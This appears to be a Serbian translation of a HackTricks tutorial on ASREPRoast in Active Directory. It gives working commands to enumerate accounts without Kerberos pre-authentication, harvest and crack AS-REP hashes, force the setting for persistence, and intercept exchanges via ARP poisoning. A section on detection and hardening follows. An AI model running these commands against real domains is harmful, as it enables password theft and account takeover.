# ASREPRoast

{{#include ../../banners/hacktricks-training.md}}

## ASREPRoast

ASREPRoast је безбедносни напад који искоришћава кориснике којима недостаје атрибут **Kerberos pre-authentication required**. У суштини, ова рањивост омогућава нападачима да од контролера домена (DC) затраже аутентификацију корисника, без потребе за његовом лозинком. DC затим одговара поруком шифрованом кључем изведеним из лозинке корисника, коју нападачи могу покушати да разбију ван мреже како би открили лозинку корисника.

Главни услови за овај напад су:

- **Недостатак Kerberos предаутентификације**: Циљни корисници не смеју имати омогућену ову безбедносну функцију.
- **Повезаност са контролером домена (DC)**: Нападачима је потребан приступ DC-у да би слали захтеве и примали шифроване поруке.
- **Опционални налог у домену**: Налог у домену омогућава нападачима да ефикасније пронађу рањиве кориснике путем LDAP упита. Без таквог налога, нападачи морају да погађају корисничка имена.

#### <span class="translation-source-anchor" id="enumerating-vulnerable-users-need-domain-credentials"></span>Набрајање рањивих корисника (потребни су акредитиви домена)

```bash:Using Windows
Get-DomainUser -PreauthNotRequired -verbose #List vuln users using PowerView
```

```bash:Using Linux
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host 10.100.10.5 get search --filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))' --attr sAMAccountName
```

#### <span class="translation-source-anchor" id="request-as_rep-message"></span>Затражите AS_REP поруку

```bash:Using Linux
# Installed package entrypoint (same logic as GetNPUsers.py)
impacket-GetNPUsers -no-pass -usersfile usernames.txt -dc-ip <dc_ip> <domain>/ -format hashcat -outputfile hashes.asreproast
# Use domain creds to LDAP-enumerate roastable users and request them
impacket-GetNPUsers <domain>/<user>:<pass> -request -format hashcat -outputfile hashes.asreproast
# If you are running directly from the examples/ directory
python GetNPUsers.py -no-pass <domain>/ -usersfile usernames.txt -format hashcat -outputfile hashes.asreproast
```

```bash:Using Windows
.\Rubeus.exe asreproast /format:hashcat /outfile:hashes.asreproast [/user:username] [/aes]
Get-ASREPHash -Username VPN114user -verbose #From ASREPRoast.ps1 (https://github.com/HarmJ0y/ASREPRoast)
```

> [!WARNING]
> Rubeus подразумевано захтева **RC4** , па Event ID **4768** обично приказује **тип предаутентификације 0** и **тип шифровања улазнице 0x17**. Ако додате **`/aes`** (или је RC4 онемогућен за циљ), очекујте **AES типове шифровања** .<sup>[[2]](#references)</sup>

#### <span class="translation-source-anchor" id="quick-one-liners-linux"></span>Кратке једноредне команде (Linux)

- Прво набројте потенцијалне циљеве (нпр. из процурелих путања из верзија) помоћу Kerberos userenum: `kerbrute userenum users.txt -d domain --dc dc.domain`
- Уз NetExec покушајте да разбијете лозинке за целу листу корисничких имена без важећих акредитива: `netexec ldap <dc> -u users.txt -p '' --asreproast out.asreproast`<sup>[[3]](#references)[[4]](#references)</sup>
- Ако имате акредитиве, нека NetExec упита LDAP и затражи све налоге подложне AS-REP нападу уместо вас: `netexec ldap <dc> -u <user> -p '<pass>' --asreproast out.asreproast [--kdcHost <dc_fqdn>]`<sup>[[3]](#references)</sup>
- Ако излаз почиње са **`$krb5asrep$23$`**, разбијте га помоћу Hashcat-а **`-m 18200`**. Ако почиње са **`$krb5asrep$17$`** или **`$krb5asrep$18$`**, предност дајте програму John **`--format=krb5asrep`**.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="cracking"></span>Разбијање лозинки

Не претпостављајте да сваки AS-REP напад користи RC4. Савремени алати могу да врате **RC4** (`$krb5asrep$23$`) или **AES** (`$krb5asrep$17$` / `$krb5asrep$18$`), у зависности од траженог/договореног типа шифровања. **`hashcat -m 18200`** је за **etype 23**, док **John** директно обрађује `krb5asrep` за **17/18/23**.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
john --format=krb5asrep --wordlist=passwords_kerb.txt hashes.asreproast
hashcat -m 18200 -a 0 hashes.asreproast passwords_kerb.txt # RC4 / etype 23
```

### <span class="translation-source-anchor" id="persistence"></span>Перзистентност

Присилно подесите да **предаутентификација** није потребна за корисника над којим имате дозволу **GenericAll** (или дозволе за упис својстава):

```bash:Using Windows
# Toggle DONT_REQ_PREAUTH on (run it again to toggle it back off during cleanup)
Set-DomainObject -Identity <username> -XOR @{useraccountcontrol=4194304} -Verbose
```

```bash:Using Linux
# Enable ASREPRoastability
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host 10.100.10.5 add uac -f DONT_REQ_PREAUTH 'target_user'
# Cleanup
bloodyAD -u user -p 'totoTOTOtoto1234*' -d crash.lab --host 10.100.10.5 remove uac -f DONT_REQ_PREAUTH 'target_user'
```

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Otkrivanje i ojačavanje zaštite

Uspešan **AS-REP zahtev bez predautentifikacije** generiše događaj **4768** na DC-u sa vrednostima `Status=0x0` i `PreAuthType=0`; to beleži zahtev, a ne dokazuje da je neko razbio šifru odgovora ili kompromitovao nalog. Nemojte zahtevati RC4 u detekciji: `TicketEncryptionType=0x17` je koristan signal slabe enkripcije, ali napadač može da zatraži AES (vrednosti u evidenciji događaja `0x11`/`0x12`). Na Windows Serveru 2016 i novijim verzijama, uz kumulativno ažuriranje od 14. januara 2025. (ili novije), verzija 2 događaja 4768 prikazuje i `ClientAdvertizedEncryptionTypes`, podržane etipe naloga/DC-a i dostupne ključeve.<sup>[[5]](#references)</sup>

Praktična pretraga označava klijenta koji oglašava samo RC4 dok nalog ima AES ključeve, a zatim povezuje nalete zahteva sa jedne izvorne IP adrese ka više korisnika bez predautentifikacije. Napravite osnovni profil legitimnih izuzetaka umesto da generišete upozorenje za svaki događaj `PreAuthType=0`.

Radi pripisivanja aktivnosti, normalizujte polje `IpAddress` (koje može sadržati IPv4 adresu mapiranu u oblik `::ffff:`) i uporedite vremenski period sa događajima 4769 za servisne tikete ili 5140 za pristup deljenim resursima. Ti događaji mogu navesti naloge aktivne sa iste adrese, ali AS-REP zahtev bez predautentifikacije ne zahteva autentifikovan nalog. Deljeni računari, NAT, proksi serveri i više sesija znače da podudaranje IP adresa **ne** otkriva osobu ili nalog koji je poslao AS-REQ. Tretirajte povezane naloge kao tragove za istragu i potvrdite ih dokazima sa krajnje tačke ili mreže.<sup>[[5]](#references)[[7]](#references)[[8]](#references)</sup>

Trajno rešenje je da isključite opciju **Ne zahtevaj Kerberos predautentifikaciju** za sve korisnike kojima ona nije neophodna i da promenite lozinke izloženih naloga. Ako izuzetak ne može da se ukloni, koristite dugu, nasumično generisanu lozinku i minimalne privilegije. Onemogućavanje RC4 povećava cenu razbijanja lozinke, ali ne uklanja mogućnost napada, jer se AES AS-REP odgovori i dalje mogu razbijati van mreže.<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="asreproast-without-credentials"></span>ASREProast bez akreditiva

Napadač na putanji može da presretne AS-REP vraćen tokom uobičajene, predautentifikovane AS razmene i pripremi njegov šifrovani deo za razbijanje lozinke van mreže. Za razliku od klasičnog ASREPRoasting-a, za ovo nije potreban `DONT_REQ_PREAUTH`; međutim, dobijaju se samo nalozi čija je Kerberos razmena zaista presretnuta. **ASRepCatcher** podrazumevano zauzima tu poziciju jednostranim ARP trovanjem, ili može da koristi saobraćaj iz neke druge MitM tehnike uz `--disable-spoofing`.<sup>[[6]](#references)</sup>\
Ako vas zanima srodna tehnika bez akreditiva koja vraća **servisni tiket** umesto **TGT-a** za nalog bez predautentifikacije, pogledajte [Kerberoast](kerberoast.md).

U režimu `relay`, [ASRepCatcher](https://github.com/Yaxxine7/ASRepCatcher) prosleđuje presretnute AS-REQ zahteve i nameće **RC4** ako ga obe strane i dalje dozvoljavaju. Režim `listen` ne menja pakete i zato hvata enkripcioni tip koji su klijent i DC dogovorili. Kad god je moguće, ograničite trovanje pomoću `-t`/`-tf` umesto da zahvatite celu podmrežu.<sup>[[6]](#references)</sup>

```bash
# Actively acting as a proxy between the clients and the DC, forcing RC4 downgrade if supported
ASRepCatcher relay -dc $DC_IP

# Disabling ARP spoofing, the mitm position must be obtained differently
ASRepCatcher relay -dc $DC_IP --disable-spoofing

# Passive listening of AS-REP packets, no packet alteration
ASRepCatcher listen

# Scope targets and save directly in Hashcat format
ASRepCatcher relay -dc $DC_IP -t 192.168.1.0/24 -outfile hashes.asreproast -format hashcat
```

---



---

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [AS-REP napad – ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/as-rep-roasting-using-rubeus-and-hashcat)
- [2] [Roastovanje AES AS-REP-ova – MWR CyberSec](https://mwrcybersec.com/roasting-aes-as-reps)
- [3] [NetExec Wiki – ASREPRoast](https://www.netexec.wiki/ldap-protocol/asreproast)
- [4] [0xdf – HTB Bruno (AS-REP roasting → ZipSlip → otmica DLL-a)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [5] [Microsoft – Događaj 4768: Zatražen je Kerberos autentifikacioni tiket](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [6] [Yaxxine7 – ASRepCatcher](https://github.com/Yaxxine7/ASRepCatcher)
- [7] [Microsoft – безбедносни догађај 4769](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [8] [Microsoft – безбедносни догађај 5140](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-5140)
{{#include ../../banners/hacktricks-training.md}}
